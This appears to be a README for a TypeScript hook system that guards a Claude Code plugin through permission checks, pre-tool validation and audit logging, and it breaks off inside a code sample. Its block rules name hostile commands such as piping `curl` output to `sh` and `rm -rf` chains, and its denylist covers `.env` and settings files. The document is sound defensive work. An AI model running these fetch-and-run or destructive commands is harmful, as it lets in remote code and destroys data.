# OrchestKit Hooks - TypeScript/ESM

TypeScript hook system for the OrchestKit Claude Plugin. Provides lifecycle automation, permission management, and validation for Claude Code operations.

## Overview

The hooks system intercepts Claude Code operations at various lifecycle points to provide:

- **Permission management** - Auto-approve safe operations, block dangerous commands
- **Pre-execution validation** - Git protection, security checks, quality gates
- **Post-execution tracking** - Audit logging, pattern extraction, error tracking
- **Context enhancement** - Inject additional context before tool execution (CC 2.1.9)
- **Session lifecycle** - Setup, initialization, cleanup, and maintenance

**Architecture:**
- TypeScript source → ESM split bundles → Event-based deployment
- 11 event-specific bundles (the unified bundle was removed with `src/index.ts`)
- 89% per-load savings (~35KB average vs 324KB unified)
- Zero dependencies in production bundles
- CC 2.1.17 compliant (engine field), CC 2.1.16 compliant (Task Management), CC 2.1.9 compliant (additionalContext)
- CC 2.1.78 compliant: StopFailure event, CLAUDE_PLUGIN_DATA persistent storage, effort frontmatter
- CC 2.1.81 re-clone safe: All mutable state uses CLAUDE_PLUGIN_DATA or project-local `.claude/` — never CLAUDE_PLUGIN_ROOT
- CC 2.1.88 compliant: PermissionDenied hooks, absolute file_path, compound if matching, `auto` permission mode
- CC 2.1.89 compliant: `defer` permission decision, TaskCreated hook, named subagent typeahead, headless-defer hook
- CC 2.1.91 compliant: MCP `_meta["anthropic/maxResultSizeChars"]` respected by mcp-output-transform, `disableSkillShellExecution` awareness
- CC 2.1.98 compliant: Monitor tool in workflow skills, SCRIPT_CAPS enforcement, bg subagent partial progress handling, hook stderr display awareness
- CC 2.1.101 compliant: 253-entry version matrix, deny-overrides-ask in dangerous-command-blocker (removed in #3841), 26 skill frontmatter corrections (context/agent fields now enforced), dynamic MCP inheritance for subagents
- CC 2.1.158 compliant: 460-entry version matrix (catalogued through 2.1.158 — MessageDisplay 2.1.152, dynamic workflows + Opus 4.8 2.1.154, .claude/skills autoload 2.1.157), `MessageDisplay` event in the HookEventName union, `disallowed-tools` frontmatter. Counts: `claude plugin details ork` is the source of truth.
- CC 2.1.162 compliant: 478-entry version matrix (catalogued through 2.1.162 — workflow→ultracode rename 2.1.160, parallel-tool independent failure + mcp secret redaction 2.1.161, agents --json waitingFor + dedicated search tools + WebFetch preapproved-domain fix 2.1.162); 2.1.159 is infra-only. Floor 2.1.183 (deliberate owner decision 2026-06-20, renewing the 2026-06-10 strict bump: strict floor=latest=latest_known, support only the newest CC; override expires 2026-09-20).
- CC 2.1.179 adoption: `latest_known` 2.1.176 → 2.1.179 (the version matrix is now 2 stamped constants — `MIN_CC_VERSION` + `LATEST_KNOWN_CC` — after the #2229 THIN; no more hand-maintained catalogue). 2.1.178 features adopted into docs (`Tool(param:value)` permission rules e.g. `Agent(model:opus)`, MCP `disallowedTools` now enforced in subagents, nested `.claude/skills` + closest-wins precedence, workflow keyword now explicit-phrase only). 2.1.177/2.1.179 are bugfix-only (no snapshots). Subtraction pass (`shared/rules/cc-native-first.md`): 0 ork code removable — `Tool(param:value)` is orthogonal to the model-cost-advisor + fable-spend-consent hooks. Floor was 2.1.170 at that point (override); bumped to 2.1.183 in the adoption below.
- CC 2.1.183 adoption: floor 2.1.170 → 2.1.183 (strict pin renewed 2026-06-20). **2.1.178 hard-removed the `TeamCreate`/`TeamDelete` tools** — migrated 14 agents + 9 team-mode skills to the implicit-team model (`Agent(name=...)` + `CLAUDE_CODE_EXPERIMENTAL_AGENT_TEAMS=1` in settings); `team_name` is kept as ork's `team-size-gate`/`team-member-start` key (CC 2.1.178 accepts-but-ignores it). Bare `Task` tool → `Agent` in 15 skills' allowed-tools. No new ork-consumed hook output field landed 2.1.171–2.1.183: `continueOnBlock` (2.1.177) is a hooks.json flag that CC honors on prompt hooks only (measured on 2.1.295; ork carries it on no command hook, #4684); `reloadSkills` (2.1.173) + `MessageDisplay` (2.1.152) stay unhooked (no use case); Stop/SubagentStop `additionalContext` opt-out unchanged. Subtraction pass: 0 ork hook code removable. Follow-up: re-verify `getTeamMembers()` (`~/.claude/teams/<name>/config.json`) is still populated under implicit teams.
- Event coverage: CwdChanged + FileChanged were deliberately unhooked at the time; both are hooked now (`lifecycle/cwd-changed` and the webhook forwarder), see the registry table below

---

## Directory Structure

```
hooks/
├── src/                     # TypeScript source files
│   ├── index.ts            # Main hook registry and exports
│   ├── types.ts            # TypeScript type definitions
│   ├── entries/            # Event-based entry points (Phase 4)
│   │   ├── permission.ts   # Permission hooks entry (8KB)
│   │   ├── pretool.ts      # PreToolUse hooks entry (48KB)
│   │   ├── posttool.ts     # PostToolUse hooks entry (58KB)
│   │   ├── prompt.ts       # UserPromptSubmit hooks entry (57KB)
│   │   ├── lifecycle.ts    # SessionStart/SessionEnd entry (31KB)
│   │   ├── stop.ts         # Stop event hooks entry (33KB)
│   │   ├── subagent.ts     # SubagentStart/Stop entry (56KB)
│   │   ├── notification.ts # Notification hooks entry (5KB)
│   │   ├── setup.ts        # Setup hooks entry (24KB)
│   │   ├── skill.ts        # Skill hooks entry (52KB)
│   │   └── agent.ts        # Agent hooks entry (8KB)
│   ├── lib/                # Shared utilities
│   │   ├── common.ts       # Logging, output builders, environment
│   │   ├── git.ts          # Git operations and validation
│   │   ├── guards.ts       # Conditional execution predicates
│   │   ├── path-containment.ts  # SEC: EXCLUDED_DIRS, isInsideDir, resolveRealPath (v7.27.1)
│   │   └── bash-patterns.ts     # SEC: Unified REJECT_PATTERNS for dangerous commands (v7.27.1)
│   ├── permission/         # Permission hooks (4) — includes headless-defer (CC 2.1.89)
│   ├── pretool/            # Pre-execution hooks (30)
│   │   ├── bash/           # Bash command hooks
│   │   ├── write-edit/     # File operation hooks
│   │   ├── Write/          # Write-specific hooks
│   │   ├── mcp/            # MCP integration hooks
│   │   ├── input-mod/      # Input modification hooks
│   │   └── skill/          # Skill tracking hooks
│   ├── posttool/           # Post-execution hooks (22)
│   │   ├── (root)/         # General post-tool hooks
│   │   ├── write/          # Write tracking hooks
│   │   ├── bash/           # Bash tracking hooks
│   │   ├── skill/          # Skill optimization hooks
│   │   └── write-edit/     # File lock hooks
│   ├── prompt/             # Prompt enhancement hooks (12)
│   ├── subagent-start/     # Subagent spawn hooks (5)
│   ├── subagent-stop/      # Subagent completion hooks (11)
│   ├── notification/       # Notification hooks (3)
│   ├── permission-denied/  # PermissionDenied hooks (5) — CC 2.1.88+
│   ├── instructions-loaded/ # InstructionsLoaded hooks (dispatcher + session audit)
│   │   ├── instructions-loaded-dispatcher.ts  # Main dispatcher
│   │   ├── types.ts                           # Shared interfaces
│   │   ├── token-budget-tracker.ts            # Token budget estimation
│   │   └── content-dedup.ts                   # Duplicate content scanner
│   ├── stop/               # Session stop hooks (12 handlers, CC-native async entries)
│   ├── lifecycle/          # Lifecycle hooks (17)
│   ├── setup/              # Setup and maintenance hooks (9)
│   ├── agent/              # Agent-specific hooks (5)
│   └── skill/              # Skill validation hooks (22)
├── dist/                   # Compiled output (10 split bundles); release-owned, never committed from a feature branch (#3578)
│   ├── permission.mjs      # Permission bundle (8KB)
│   ├── pretool.mjs         # PreToolUse bundle (48KB)
│   ├── posttool.mjs        # PostToolUse bundle (58KB)
│   ├── prompt.mjs          # UserPromptSubmit bundle (57KB)
│   ├── lifecycle.mjs       # Lifecycle bundle (31KB)
│   ├── stop.mjs            # Stop bundle (79KB - 7 hooks consolidated)
│   ├── subagent.mjs        # Subagent bundle (56KB)
│   ├── notification.mjs    # Notification bundle (5KB)
│   ├── setup.mjs           # Setup bundle (24KB)
│   ├── skill.mjs           # Skill bundle (52KB)
│   └── bundle-stats.json   # Build metrics
├── bin/
│   ├── run-hook.mjs               # CLI runner (loads event-specific bundles)
│   ├── stop-uncommitted-check.mjs # Warns about unsaved work on exit
│   └── decision-history.mjs       # Decision tracking utility
├── package.json            # NPM configuration
├── tsconfig.json           # TypeScript configuration
└── esbuild.config.mjs      # Build configuration (split bundles)

**Total:** <!--ork:hooks-->129<!--/ork--> hooks (<!--ork:hooks-global-->119<!--/ork--> global + <!--ork:hooks-agent-->0<!--/ork--> agent-scoped + <!--ork:hooks-skill-->10<!--/ork--> skill-scoped)
```

---

## CC version behavior notes

> **Matcher-group `if:` keys removed, the documented `if` field is per-hook only (#4060):** hooks.json shipped two `"if"` keys on the **matcher group** (sibling of `matcher`, PreToolUse[7] on `pretool/ask/headless-responder`, PermissionRequest[0] on `permission/unified-dispatcher`). The CC hooks schema has no `if` key at that level in any documented version: the `if` field is defined on the **hook command object** (inside `hooks[]`, next to `type`/`command`; https://code.claude.com/docs/en/whats-new/2026-w13 introduced it there), and even there it "supports only a single permission rule without logical operators" (https://code.claude.com/docs/en/hooks, Common fields). CC 2.1.268 therefore reported both keys as unknown and ignored them on every session start. Nothing in CC 2.1.264 to 2.1.268 changed hook `if` support (doctor matrix #4058: 2.1.264 was never published, and the 2.1.265 to 2.1.268 rows carry no hook-schema item). Both keys are removed. Behaviour is preserved by the mechanisms the schema does support: the `matcher` on each group already scopes its hooks to the tool (`AskUserQuestion`, `Bash`), `headless-responder` self-guards on headless mode and empty question sets, and the unified-dispatcher members self-gate on dangerous input (REJECT_PATTERNS, SECURITY_BLOCKLIST, compound-command rejection). The PermissionRequest condition could never have worked as written even at the documented level: it is an 11-rule `||` chain, and `if` admits one rule; gating the auto-approver to dangerous commands would also have stopped it ever seeing the safe commands it exists to approve, the exact defect #3430/#3438 found on the PreToolUse sibling. This **supersedes the #1941 note below**: that entry said the gates "activated at the 2.1.148 floor"; whatever matched there, a matcher-group `if` is not a schema key, and at the current floor (2.1.251) through 2.1.268 the loader rejects it. A SCHEMA KEYS check in `scripts/validate-registry.mjs` now fails on unknown keys per hook entry against the allowlist (matcher, hooks), with negative controls in `tests/unit/test-hooks-schema-keys.sh`, so the class cannot return silently.

> **`if:` conditions activated at the 2.1.148 floor (CC 2.1.147 fix):** Two compound `Bash(...)` `if:` conditions in `hooks.json` — the PreToolUse list gating `sync-bash-dispatcher` (and its `dangerous-command-blocker` chain, removed in #3841) and the PermissionRequest list gating `permission/unified-dispatcher` — were **silent no-ops on CC < 2.1.148** (specific `if:` patterns never matched before the 2.1.147 fix). The floor bump to 2.1.148 activated them: the dangerous-command-blocker chain then ran for guarded Bash calls, and the leading-wildcard clauses `Bash(* && rm -rf *)` / `Bash(* | xargs rm *)` fire for the first time. The verb overlap between the two conditions is **cross-event** (PreToolUse advisory/block vs PermissionRequest approval gate) — deliberate layered defense, not duplication; do not dedup. (#1941)

> **Prompt-type hooks measured out for the Bash guards (2026-08-29):** CC's `type: "prompt"` hook sends the hook input to a fast model for a single-turn allow/deny. Decision 1 of the adopt-all plan asked whether the two regex guards with recorded false positives (`git-validator`, `dangerous-command-blocker`) should become prompt hooks. A/B on the guards' own unit-test corpus (`scripts/measure/prompt-guard-corpus.mjs`, `prompt-guard-ab.mjs`, results in `tests/fixtures/prompt-guard-ab/`): on the 142 dangerous-command cases the regex guard reproduces its label 142 times, the prompt hook 129 (10 false denies, every `pkill -f <one process>` and `rm -rf` under a system-looking path; 3 missed asks), and on the 23 git-validator cases 23 vs 22, the miss being a commit on a protected branch, which a prompt hook cannot see because its input carries no branch or worktree state, the exact axis of the recorded false positives. Latency p50 5.4 s, p95 13.8 s per Bash call against 6 ms in-process; $0.027 list per call. A prompt hook also has no `ask` answer. Not registered; the harness stays so the measurement can be repeated when the corpus or the fast model changes.

> **SubagentStop hooks are EnterWorktree-refresh-safe (CC 2.1.141):** `unified-dispatcher` and `subagent-scope-auditor` read `transcript_path`, which CC 2.1.141 fixed to refresh after `EnterWorktree` switches cwd. Both guard file access with `existsSync` / `try-catch` and degrade to silent success or `null` when the path is missing — refresh-safe by design, no change required. (#1929)

## Hook Types

### Permission Hooks (PermissionRequest)
Auto-approve or deny permission requests based on safety rules.

**Opt-in (`ORK_PERMISSION_AUTO_APPROVE`, default OFF):**
`permission/auto-approve-project-writes`, `permission/auto-approve-safe-bash`, and
`permission/learning-tracker` emit `decision.behavior: allow` only when
`ORK_PERMISSION_AUTO_APPROVE=1`. With the flag unset or any other value, they
pass through so Claude Code shows its normal permission dialog. This is the
#4374 security hold: fixing the F11 output shape without an opt-in would have
turned previously inert hooks into live auto-approve for every install.
Opt-in also auto-approves the safe-bash test runners (pytest, npm run/test), so
enabling it means acceptEdits plus auto-approved runners.

**Hard denylist (enforced even when enabled):** Write/Edit auto-approve never
allows a resolved real path matching `settings*.json`, `.mcp.json`, `plugin.json`
(any depth), `.claude/**`, `.github/**`, `.husky/**`, `.env` / `.env.*`, or the
files `lib/sink-registry.ts` reads (`plugin.json`, `.claude/settings.local.json`).
See `lib/permission-auto-approve.ts`. Related open finding: #4218 (HTTP sinks
from those configs).

**Examples:**
- `permission/auto-approve-readonly` - Auto-approve Read, Glob, Grep
- `permission/auto-approve-safe-bash` - Auto-approve safe bash commands (opt-in)
- `permission/auto-approve-project-writes` - Auto-approve writes to project directory (opt-in)

> **`--dangerously-skip-permissions` scope (CC 2.1.121 + 2.1.126):** the flag now bypasses prompts for writes to `.claude/skills/`, `.claude/agents/`, `.claude/commands/` (since 2.1.121) and `.claude/`, `.git/`, `.vscode/`, shell config files (since 2.1.126). Catastrophic removal commands (`rm -rf` on system paths, etc.) still prompt. Permission hooks above are the only line of defense in shared/CI environments — do NOT recommend `--dangerously-skip-permissions` for those contexts. See `src/skills/setup/SKILL.md` for the full policy.

### PreTool Hooks (PreToolUse)
Execute BEFORE a tool runs, can inject context or block execution.

**Examples:**
- `pretool/bash/sync-bash-dispatcher` - The synchronous Bash entry: runs `headless-defer`, `network-egress-guard`, the gh label and milestone enforcers, then the advisory dispatcher and the later checks, in that order
- `pretool/bash/network-egress-guard` - Deny commands that execute fetched remote content (`curl url | sh`)
- `pretool/Write/architecture-change-detector` - Detect major architecture changes

**CC 2.1.9 Feature:** Use `additionalContext` to inject guidance before execution.

### PostTool Hooks (PostToolUse)
Execute AFTER a tool completes, used for logging and tracking.

**Examples:**
- `posttool/audit-logger` - Log all tool executions
- `posttool/unified-error-handler` - Track and categorize errors

### Prompt Hooks (UserPromptSubmit)
Enhance user prompts with additional context before processing.

**Examples:**
- `prompt/context-injector` - Inject session context
- `prompt/skill-auto-suggest` - Suggest relevant skills

### Lifecycle Hooks
Session and instance lifecycle management.

**Events:**
- `SessionStart` - Initialize session, load context
- `SessionEnd` - Save state, cleanup (CC 2.1.74: `hook.timeout` now respected; env override: `CLAUDE_CODE_SESSIONEND_HOOKS_TIMEOUT_MS`)
- `Stop` - User stops conversation, trigger compaction. **Error-loop safety:** all hooks return silent success. CC 2.1.78 fixed the original loop; CC 2.1.163 now permits Stop/SubagentStop to return `additionalContext`, but ork opts out (no consumer, avoids loop regression)
- `StopFailure` - API error termination (CC 2.1.78). Flushes state, writes emergency handoff. **Must be async.** See `stop/stop-failure-handler.ts`
- `Setup` - First-run setup, maintenance tasks
- `SubagentStart` - Subagent spawn validation
- `SubagentStop` - Subagent completion tracking (includes `agent_transcript_path` for post-mortem, CC 2.1.69)
- `PreCompact` - Guard a manual `/compact` while background agents run
- `PostCompact` - Observed only (webhook forwarding); PostCompact hooks have no decision control, so they cannot add context (CC 2.1.76)
- `Elicitation` - MCP server requests structured user input (CC 2.1.76)
- `ElicitationResult` - User responds to elicitation (CC 2.1.76)
- `InstructionsLoaded` - Fires per CLAUDE.md/rules file load (CC 2.1.83)
- `ConfigChange` - Settings changed mid-session (CC 2.1.49)
- `TaskCreated` / `TaskCompleted` - Task lifecycle tracking (CC 2.1.84)
- `TeammateIdle` - Teammate agent idle detection (CC 2.1.33)
- `WorktreeCreate` / `WorktreeRemove` - Worktree lifecycle (CC 2.1.69)
- `CwdChanged` - Working directory changed (CC 2.1.83) — hooked: `lifecycle/cwd-changed` + webhook forwarder
- `FileChanged` - File modified externally (CC 2.1.83) — hooked: webhook forwarder only (PostToolUse still covers tool writes)
- `PreModelSwitch` / `PostModelSwitch` - Session model change, before (can allow/deny/ask) and after (CC 2.1.251, #3789) — hooked: `lifecycle/model-switch-consent`, `lifecycle/model-switch-telemetry`

### Notification Hooks (Notification)
Handle notifications and alerts.

**Examples:**
- `notification/desktop` - Desktop notifications for completion
- `notification/sound` - Sound alerts for errors

### PermissionDenied Hooks (CC 2.1.88+)
Fire when the user denies a tool call or auto mode skips it. Can return `{retry: true}` to re-attempt safe operations.

**Hooks (via unified-dispatcher):**
- `permission-denied/denial-logger` - Audit trail to `.claude/feedback/permission-denials.jsonl`
- `permission-denied/denial-notification` - Desktop notification on 3+ denials in 60s
- `permission-denied/safe-command-retry` - Retry safe read-only Bash commands
- `permission-denied/project-write-retry` - Retry writes inside project directory
- `permission-denied/denial-notification` - Desktop alert for repeated denials

---

## Persistent Storage (CC 2.1.78)

CC 2.1.78 introduced `CLAUDE_PLUGIN_DATA` — a persistent directory that survives plugin updates (`/plugin uninstall` prompts before deleting it).

### Path Resolution

All session-scoped storage uses `lib/paths.ts` which checks `CLAUDE_PLUGIN_DATA` first:

```
CLAUDE_PLUGIN_DATA set:
  sessions  → $CLAUDE_PLUGIN_DATA/sessions/{session_id}/
  analytics → $CLAUDE_PLUGIN_DATA/analytics/
  once-flags→ $CLAUDE_PLUGIN_DATA/sessions/{session_id}/once-flags/

CLAUDE_PLUGIN_DATA not set (CC < 2.1.78 fallback):
  sessions  → {project}/.claude/memory/sessions/{session_id}/
  analytics → {project}/.claude/memory/analytics/
  once-flags→ {project}/.claude/memory/sessions/{session_id}/once-flags/
```

### Key Functions

| Function | Location | Returns |
|----------|----------|---------|
| `getPluginDataDir()` | `lib/paths.ts` | `CLAUDE_PLUGIN_DATA` value or `null` |
| `getSessionStorageDir()` | `lib/paths.ts` | `PLUGIN_DATA/sessions` or `.claude/memory/sessions` |
| `getAnalyticsStorageDir()` | `lib/paths.ts` | `PLUGIN_DATA/analytics` or `.claude/memory/analytics` |
| `getPluginDataDir()` | `lib/common.ts` | Re-export from `paths.ts` |

### Consumers

- `lib/session-tracker.ts` — event JSONL + counter persistence
- `prompt/unified-dispatcher.ts` — once-per-session flags + prompt hash delta detection
- `stop/stop-failure-handler.ts` — emergency handoff file (uses `project_dir` directly, not PLUGIN_DATA)

**Rule:** Never hardcode `.claude/memory/sessions/` — always use `getSessionStorageDir()` or `getPromptSessionDir()` to respect PLUGIN_DATA.

---

## CLAUDE_ENV_FILE Pattern

CC provides a `CLAUDE_ENV_FILE` env var to hooks running on `SessionStart`, `CwdChanged`, `FileChanged`, and `ConfigChange` events. Hook scripts write `export KEY=value` lines to this file, and CC reads them back after execution. **The values reach the Bash tool's environment for the rest of the session. They do NOT reach later hooks.**

That second sentence is a measurement, not the documented contract. An earlier version of this section said "all future hook invocations in the session", and `sandbox-posture` was designed on that claim before it was measured dead (#3806, 2026-08-30, CC 2.1.251, `claude -p` with `--settings` hooks and a loopback Messages-API stub):

| observer | `CLAUDE_ENV_FILE` present | sees `PROBE_EXPORTED` written at SessionStart |
|---|---|---|
| SessionStart hook | yes | n/a (it wrote it) |
| PostToolUse hook (Bash) | unset | **unset** |
| Stop hook | unset | **unset** |
| Bash tool command (`echo ${PROBE_EXPORTED}`) | n/a | **yes** |

Same result for a plugin hook (async) and for a sub-hook inside the sync `sync-session-dispatcher`. Whether that is a CC bug or the intended scope of the feature is not settled upstream; until it is, the file is a way to put a variable in front of shell commands, and hook-to-hook state goes through files.

> **Effort awareness (CC 2.1.133+)**: Hooks can read `$CLAUDE_EFFORT` (or the `effort.level` JSON input field) directly to gate expensive checks on `high`/`xhigh` and skip them on `low`. Bash tool commands also see `$CLAUDE_EFFORT`. See `src/skills/configure/references/cc-version-settings.md` ("Hooks Now Receive `effort.level` Input + `$CLAUDE_EFFORT` Env").

### How It Works

```
Hook receives CLAUDE_ENV_FILE=~/.claude/session-env/<sid>/sessionstart-hook-0.sh
    ↓
Hook appends: export ORK_DEBUG=1
    ↓
CC reads the file after hook exits
    ↓
Bash tool commands see $ORK_DEBUG        (measured)
Later hooks do NOT see process.env.ORK_DEBUG   (measured, #3806)
```

### When to Use

| Use Case | CLAUDE_ENV_FILE | File-Based State |
|----------|-----------------|------------------|
| A flag a shell command run by Claude should see (`$ORK_DEBUG` in a script) | **Preferred** | Not visible to Bash |
| A flag a LATER HOOK must read (debug level, detected tier, sandbox posture) | Does not arrive | **Use this** (flag file or state file) |
| Complex structured data (JSON objects, arrays) | Not suitable | **Use this** |
| Data needed across sessions | Not suitable | **Use this** |

### TypeScript Example

```typescript
import { appendFileSync } from 'node:fs';
import { getEnvFile } from '../lib/common.js';

/**
 * Put a session-scoped variable in front of the Bash tool.
 * Later hooks will NOT see process.env[key] (#3806); if a hook
 * needs the value, write a flag or state file it can read as well.
 */
function setBashEnv(key: string, value: string): void {
  const envFile = getEnvFile();
  try {
    appendFileSync(envFile, `export ${key}=${value}\n`);
  } catch {
    // Non-fatal, the env file may be absent on older CC versions
  }
}

// Usage in a SessionStart or ConfigChange hook:
setBashEnv('ORK_DEBUG', '1');
```

### Helper: `getEnvFile()`

Located in `lib/env.ts` (re-exported from `lib/common.ts`). Returns `CLAUDE_ENV_FILE` if set, falls back to legacy `.instance_env` path:

```typescript
export function getEnvFile(): string {
  if (process.env.CLAUDE_ENV_FILE) {
    return process.env.CLAUDE_ENV_FILE;
  }
  return `${getPluginRoot()}/.claude/.instance_env`;
}
```

### Adoption

`syncDebugMode()` in `config-change/settings-reload.ts` writes BOTH channels when `/debug` is toggled: `export ORK_DEBUG=1` to the env file (so a shell command Claude runs sees `$ORK_DEBUG`) and `~/.claude/logs/ork/debug-mode.flag` (what hooks actually read: `getLogLevel()` in `lib/env.ts` checks `process.env.ORK_DEBUG` and then the flag file). Before #3806 the comments called the env file "primary" and the flag file a "fallback for events that don't receive the env var"; the measurement showed no hook event receives it, so the flag file is the working path and the env export is the Bash-facing one. It is the only ork consumer of this pattern (audited 2026-08-30: `session-env-setup` writes JSON state, not exports; `cache-break-detector` persists its shape hash in a state file; every other `ORK_*` variable hooks read is operator-set).

### Constraints

- **Session-scoped only**: values do not persist across sessions. For cross-session state, use `CLAUDE_PLUGIN_DATA` or project-local files.
- **Write events**: only `SessionStart`, `CwdChanged`, `FileChanged`, `ConfigChange` receive the env var.
- **Readers**: Bash tool commands. Not later hooks (#3806).
- **String values only**: no JSON, no arrays. For structured data, use file-based state.
- **No deletion**: you cannot unset a previously exported variable via this file. To "disable" a flag, overwrite it with an empty value (`export ORK_DEBUG=`).

---

## Development Commands

### Building

```bash
# Build production bundle (minified). The output under dist/ is release-owned
# (#3578): keep it on disk for tests, do not commit it; the release-please
# branch rebuilds it and CI fails a feature PR that changes it.
npm run build

# Build and watch for changes (development)
npm run build:watch

# Type check without building
npm run typecheck

# Clean build artifacts
npm run clean
```

### Testing

```bash
# Run all tests
npm test

# Run tests in watch mode
npm run test:watch
```

### Verification

```bash
# Check bundle size and stats
cat dist/bundle-stats.json

# Test a hook directly
echo '{"tool_name":"Read","session_id":"test","tool_input":{}}' | \
  node bin/run-hook.mjs permission/auto-approve-readonly

# Expected output:
# {"continue":true,"suppressOutput":true,"hookSpecificOutput":{"permissionDecision":"allow"}}
```

---

## Adding a hook with outputBlock or an advisory

`continueOnBlock` is valid on `type: "prompt"` hooks only. CC drops it on command hooks, and Claude Desktop refuses the whole plugin for it, so `tests/unit/test-hooks-json-shipped-schema.sh` fails on it (#4684). On a command hook, `outputBlock` is a full block; use `outputNotify` to warn and continue.

Hooks signal three outcomes via `HookResult`:

| Outcome | Shape | When to use |
|---------|-------|-------------|
| Silent success | `outputSilentSuccess()` → `{continue:true, suppressOutput:true}` | Default; nothing interesting happened |
| Advisory (continue-on-block) | `outputNotify(msg, {prefix})` → `continue:true` + `additionalContext` | You want to warn but NOT halt the tool |
| Block | `outputBlock(reason)` → `continue:false, stopReason, hookSpecificOutput.permissionDecisionReason` | Operation must be stopped (halts tool execution) |

**Pattern: graduate severity by confidence.** Start advisory, only block when multiple independent signals agree. Example from `posttool/write/stale-import-detector.ts`:

```typescript
const refs = findStaleReferences(...);
if (refs.length < MIN_SIGNAL_REFS) return outputSilentSuccess();

// Block only when (1) refs >= BLOCK_THRESHOLD, (2) co-located importer
// present, (3) no suppression comment near any import. Otherwise advise.
if (cond1 && cond2 && cond3) return outputBlock(blockReason);
return outputNotify(advisoryMessage, { prefix: 'stale-import-detector' });
```

Test the three branches with the harness in `tests/integration/hooks/`:

```bash
# Run the harness against the in-tree fixture hooks
bash tests/integration/hooks/test-continue-on-block-pattern.sh

# Or drive a single hook module directly with a JSON input
node tests/integration/hooks/lib/run-hook-fixture.mjs \
  path/to/my-hook.mjs \
  --input '{"tool_name":"Write","tool_input":{"file_path":"/tmp/x.ts"}}'
```

The harness exposes three assertion helpers: `assert_silent_success`, `assert_block <reason-substr>`, and `assert_advisory_continue <ctx-substr>`. New hooks adding a block path should add one assertion per branch.

---

## Adding a New Hook

### Step 1: Create Hook File

```bash
# Choose appropriate directory based on hook type
mkdir -p src/pretool/bash
touch src/pretool/bash/my-hook.ts
```

### Step 2: Implement Hook

```typescript
/**
 * My Hook - Brief description
 * Hook: PreToolUse (Bash)
 * CC 2.1.9 Compliant
 */

import type { HookInput, HookResult } from '../../types.js';
import { outputSilentSuccess, outputBlock, logHook } from '../../lib/common.js';
import { guardBash } from '../../lib/guards.js';

/**
 * Main hook logic
 */
export function myHook(input: HookInput): HookResult {
  // Apply guards to skip hook if conditions not met
  const guardResult = guardBash(input);
  if (guardResult) return guardResult;

  const command = input.tool_input.command || '';

  // Log hook execution
  logHook('my-hook', `Checking command: ${command}`);

  // Example: Block dangerous pattern
  if (command.includes('danger')) {
    return outputBlock('Dangerous command detected');
  }

  // Allow by default
  return outputSilentSuccess();
}
```

### Step 3: Register in Index

Add to `src/index.ts`:

```typescript
// Import hook
import { myHook } from './pretool/bash/my-hook.js';

// Add to hooks registry
export const hooks: Record<string, HookFn> = {
  // ... existing hooks ...
  'pretool/bash/my-hook': myHook,
};
```

### Step 4: Build and Test

```bash
# Build bundle
npm run build

# Test the hook
echo '{"tool_name":"Bash","session_id":"test","tool_input":{"command":"echo hello"}}' | \
  node bin/run-hook.mjs pretool/bash/my-hook
```

### Step 5: Add to Plugin Configuration

Add hook registration to `.claude/settings.json`:

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "name": "My Hook",
        "path": "./src/hooks/bin/run-hook.mjs pretool/bash/my-hook",
        "matcher": "Bash"
      }
    ]
  }
}
```

---

## Hook Input/Output Format

### Input (HookInput interface)

Received via stdin as JSON:

```typescript
interface HookInput {
  hook_event?: 'PreToolUse' | 'PostToolUse' | 'PermissionRequest' | 'UserPromptSubmit' | ...;
  tool_name: string;              // e.g., "Bash", "Write", "Read"
  session_id: string;             // CC 2.1.9 guaranteed
  tool_input: ToolInput;          // Tool-specific params
  tool_output?: unknown;          // PostToolUse only
  tool_error?: string;            // If tool errored
  exit_code?: number;             // Bash exit code
  prompt?: string;                // UserPromptSubmit only
  project_dir?: string;           // Project directory
  tool_use_id?: string;           // PreToolUse/PostToolUse correlation (CC 2.1.69)
  subagent_type?: string;         // SubagentStart/Stop
  agent_output?: string;          // SubagentStop
  agent_transcript_path?: string; // SubagentStop transcript path (CC 2.1.69)
  permission_suggestions?: Array<{type: string; tool: string}>; // PermissionRequest (CC 2.1.69)
  is_interrupt?: boolean;         // PostToolUseFailure interrupt flag (CC 2.1.69)
  // ... additional fields
}
```

### Output (HookResult interface)

Written to stdout as JSON:

```typescript
interface HookResult {
  continue: boolean;              // true = proceed, false = block
  suppressOutput?: boolean;       // Hide from user (default: false)
  systemMessage?: string;         // Message shown to user
  stopReason?: string;            // Reason for blocking (when continue=false)
  hookSpecificOutput?: {
    permissionDecision?: 'allow' | 'deny' | 'ask';  // PermissionRequest (CC 2.1.69: added 'ask')
    permissionDecisionReason?: string;             // Why allowed/denied
    additionalContext?: string;                    // CC 2.1.9: inject context
    hookEventName?: 'PreToolUse' | 'PostToolUse' | ...; // Required for additionalContext
    updatedToolOutput?: unknown;                   // Replace a tool result (current; all tools)
    updatedMCPToolOutput?: unknown;                // Deprecated synonym — ignored on CC <=2.1.183
    updatedPermissions?: Record<string, unknown>;  // Apply permission rules (CC 2.1.69)
  };
}
```

---

## Output Builders (lib/common.ts)

Use these helpers for consistent output:

```typescript
import {
  outputSilentSuccess,    // { continue: true, suppressOutput: true }
  outputSilentAllow,      // Silent permission allow
  outputBlock,            // Block with reason
  outputWithContext,      // Inject context; event label from input (#4683)
  outputPromptContext,    // Inject context (UserPromptSubmit)
  outputAllowWithContext, // Allow + inject context (PreToolUse)
  outputError,            // Show error message
  outputWarning,          // Show warning
  outputDeny,             // Deny permission with reason
} from './lib/common.js';

// Example: Silent success
return outputSilentSuccess();

// Example: Block operation
return outputBlock('Committing to main branch is not allowed');

// Example: Inject context. Pass the hook's input (or a literal event for a
// single-event hook): there is no PostToolUse default (#4683).
return outputWithContext('💡 Consider using cursor-based pagination for large datasets', input);
```

---

## Guards (lib/guards.ts)

Guards are predicates that determine if a hook should run. Return early if guard fails:

```typescript
import {
  guardBash,              // Only run for Bash tool
  guardWriteEdit,         // Only run for Write/Edit tools
  guardCodeFiles,         // Only run for .py, .ts, .js, etc.
  guardTestFiles,         // Only run for test files
  guardSkipInternal,      // Skip .claude/, node_modules/, etc.
  guardGitCommand,        // Only run for git commands
  guardNontrivialBash,    // Skip echo, ls, pwd, etc.
  guardPathPattern,       // Only run for specific paths
  guardFileExtension,     // Only run for specific extensions
} from './lib/guards.js';

export function myHook(input: HookInput): HookResult {
  // Apply guard: skip if not Bash tool
  const guardResult = guardBash(input);
  if (guardResult) return guardResult;

  // Hook logic runs only for Bash tool
  // ...
}
```

### Composite Guards

Run multiple guards in sequence:

```typescript
import { runGuards, guardBash, guardNontrivialBash } from './lib/guards.js';

export function myHook(input: HookInput): HookResult {
